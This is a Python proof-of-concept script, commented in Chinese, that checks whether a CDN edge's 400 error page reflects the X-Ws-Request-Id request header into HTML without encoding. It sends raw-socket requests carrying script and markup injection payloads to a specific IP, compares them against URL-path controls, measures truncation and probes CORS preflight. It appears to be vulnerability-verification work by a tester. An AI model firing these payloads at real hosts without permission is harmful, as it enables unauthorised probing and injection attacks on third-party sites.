#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CDN 边缘 400 错页：请求头 X-Ws-Request-Id 未做输出编码，原样落进 HTML 文本上下文
（同模板的 URL 行 / <pre> 块对 URL 与 Host 均已实体化，构成模板内决定性对照）

用法:
  python3 cdn_edge_400_header_reflection.py <ip> [port] [host]
  python3 cdn_edge_400_header_reflection.py 146.103.79.17 9999 a13g05s9.example.cc

为什么用裸 socket：浏览器/fetch 无法自设该请求头（CORS 预检不放行），
必须用能自由控制请求头的客户端 —— 原生 socket / curl / 上游代理透传。
"""
import socket
import ssl
import sys

HOSTHDR = "a13g05s9.example.cc"      # 任意可路由值即可，只影响回显文本
MARK = "qapwn99001"


def raw(host, port, req: bytes, tls=False, timeout=8):
    s = socket.create_connection((host, port), timeout=timeout)
    if tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=HOSTHDR)
    s.sendall(req)
    buf = b""
    while True:
        try:
            chunk = s.recv(65536)
        except socket.timeout:
            break
        if not chunk:
            break
        buf += chunk
    s.close()
    return buf


def get(host, port, path, extra_headers="", tls=False):
    req = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {HOSTHDR}\r\n"
        f"{extra_headers}"
        f"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()
    return raw(host, port, req, tls=tls)


def head_body(resp: bytes):
    if b"\r\n\r\n" in resp:
        h, _, b = resp.partition(b"\r\n\r\n")
        return h.decode("latin-1", "replace"), b
    return resp.decode("latin-1", "replace"), b""


def main():
    host = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 9999
    tls = port in (443, 8443)
    tag = f"{host}:{port}"

    print(f"### 目标 {tag}   Host: {HOSTHDR}\n")

    # ---------- 0) 基线：确认这是"自定义 400 错页"模板 ----------
    r0 = get(host, port, "/qaRnd1", tls=tls)
    h0, b0 = head_body(r0)
    print(f"[0] 基线 GET /qaRnd1 -> {h0.splitlines()[0].strip()}  body={len(b0)}B")
    for line in h0.splitlines():
        if line.lower().startswith(("server:", "content-type:")):
            print("    " + line.strip())
    print(f"    模板回显点存在: URL行={'URL:' in b0.decode('latin-1')}, "
          f"pre块={b'<pre' in b0}\n")

    # ---------- 1) 阴性对照：URL/Host 路径均已实体化 ----------
    r1 = get(host, port, f'/qa{MARK}"><script>alert(1)</script>', tls=tls)
    _, b1 = head_body(r1)
    t1 = b1.decode("latin-1", "replace")
    ok_enc = ("&quot;&gt;&lt;script&gt;" in t1) and ("<script>" not in t1)
    print(f"[1] 阴性对照（URL 路径注入）实体化={ok_enc}  "
          f"裸<script>出现={'<script>' in t1}")
    print("    => 期望 True：该页确有转义实现，问题不是'整页不转义'\n")

    # ---------- 2) 阳性：X-Ws-Request-Id 未编码 ----------
    r2 = get(host, port, "/qaRnd1",
             extra_headers=f'X-Ws-Request-Id: "><script>alert(1)</script>\r\n', tls=tls)
    h2, b2 = head_body(r2)
    t2 = b2.decode("latin-1", "replace")
    echo_hdr = any(l.lower().startswith("x-ws-request-id:") and '"><script>' in l
                   for l in h2.splitlines())
    echo_body = '<br>Request-Id: "><script>alert(1)</script>' in t2
    raw_script = "<script>alert(1)</script>" in t2
    print(f"[2] 阳性  body={len(b2)}B  响应头原样回显={echo_hdr}  "
          f"body内Request-Id行原样={echo_body}  裸<script>={raw_script}")
    print("    => 三项全 True 即成立\n")

    # ---------- 3) 上下文判定：HTML 文本上下文，非属性值 ----------
    payload = f'q{MARK}"><div id="{MARK}">PWNED</div><x y="'
    r3 = get(host, port, "/qaRnd1",
             extra_headers=f"X-Ws-Request-Id: {payload}\r\n", tls=tls)
    _, b3 = head_body(r3)
    t3 = b3.decode("latin-1", "replace")
    print(f"[3] 上下文: 注入标签原样落地={('<div id=\"%s\">PWNED</div>' % MARK) in t3}")
    print("    => 命中说明落在文本上下文（\" 不是属性边界），标签被当真实标记输出\n")

    # ---------- 4) 请求头唯一性：只有精确名字才反射 ----------
    print("[4] 请求头名唯一性抽样 (Request-Id / X-Forwarded-For / Referer / User-Agent):")
    for name in ("Request-Id", "X-Forwarded-For", "Referer", "User-Agent"):
        rr = get(host, port, "/qaRnd1",
                 extra_headers=f"{name}: q{MARK}\r\n", tls=tls)
        _, bb = head_body(rr)
        print(f"    {name:<18} reflected={MARK.encode() in bb}")
    print("    => 只有 X-Ws-Request-Id 命中（其余不反射）\n")

    # ---------- 5) 反射长度上限（payload 必须短） ----------
    long = "A" * 200
    r5 = get(host, port, "/qaRnd1", extra_headers=f"X-Ws-Request-Id: {long}\r\n", tls=tls)
    _, b5 = head_body(r5)
    t5 = b5.decode("latin-1", "replace")
    idx = t5.find("Request-Id: ")
    run = 0
    for ch in t5[idx + 12:]:
        if ch == "A":
            run += 1
        else:
            break
    print(f"[5] 反射长度上限：连发 200 个 A 实际保留 {run} 个（约 87 字符处截断，短 payload 不受影响）\n")

    # ---------- 6) 边界：CORS 预检不放行 => 跨站浏览器不可伪造该头 ----------
    req = (
        "OPTIONS /qaRnd1 HTTP/1.1\r\n"
        f"Host: {HOSTHDR}\r\n"
        "Origin: http://evil.example\r\n"
        "Access-Control-Request-Method: GET\r\n"
        "Access-Control-Request-Headers: x-ws-request-id\r\n"
        "Connection: close\r\n\r\n"
    ).encode()
    r6 = raw(host, port, req, tls=tls)
    h6, _ = head_body(r6)
    acao = "access-control-allow-origin" in h6.lower()
    print(f"[6] CORS 预检: {h6.splitlines()[0].strip()}  ACAO存在={acao}")
    print("    => 无 Access-Control-Allow-* ⇒ 浏览器跨站页无法设置该头，")
    print("       危害限定为'能自设请求头的一端'（非浏览器客户端 / 上游代理 / 同源脚本 / SSRF 注入点）\n")

    print("### 判据汇总")
    print("  成立: [2] 三真 + [1] True（同模板内一变量转义、一变量不转义）+ [3] 上下文为文本")
    print("  升级到 high 的条件: 任一 CORS 安全名单头也能进入 Request-Id 行（则浏览器可跨站触发）")
    print("  常见假阴性:")
    print("    - 走了会重写请求头的中间代理（必须直连/裸 socket）")
    print("    - payload 超过约 87 字符被截断，看起来'没反射'")
    print("    - 头部名拼错/大小写变体：只有精确的 X-Ws-Request-Id 进入该位置")
    print("    - 打到了业务 vhost 的 200 页面而不是边缘 400 错页（任意不存在的路径才会命中模板）")


if __name__ == "__main__":
    main()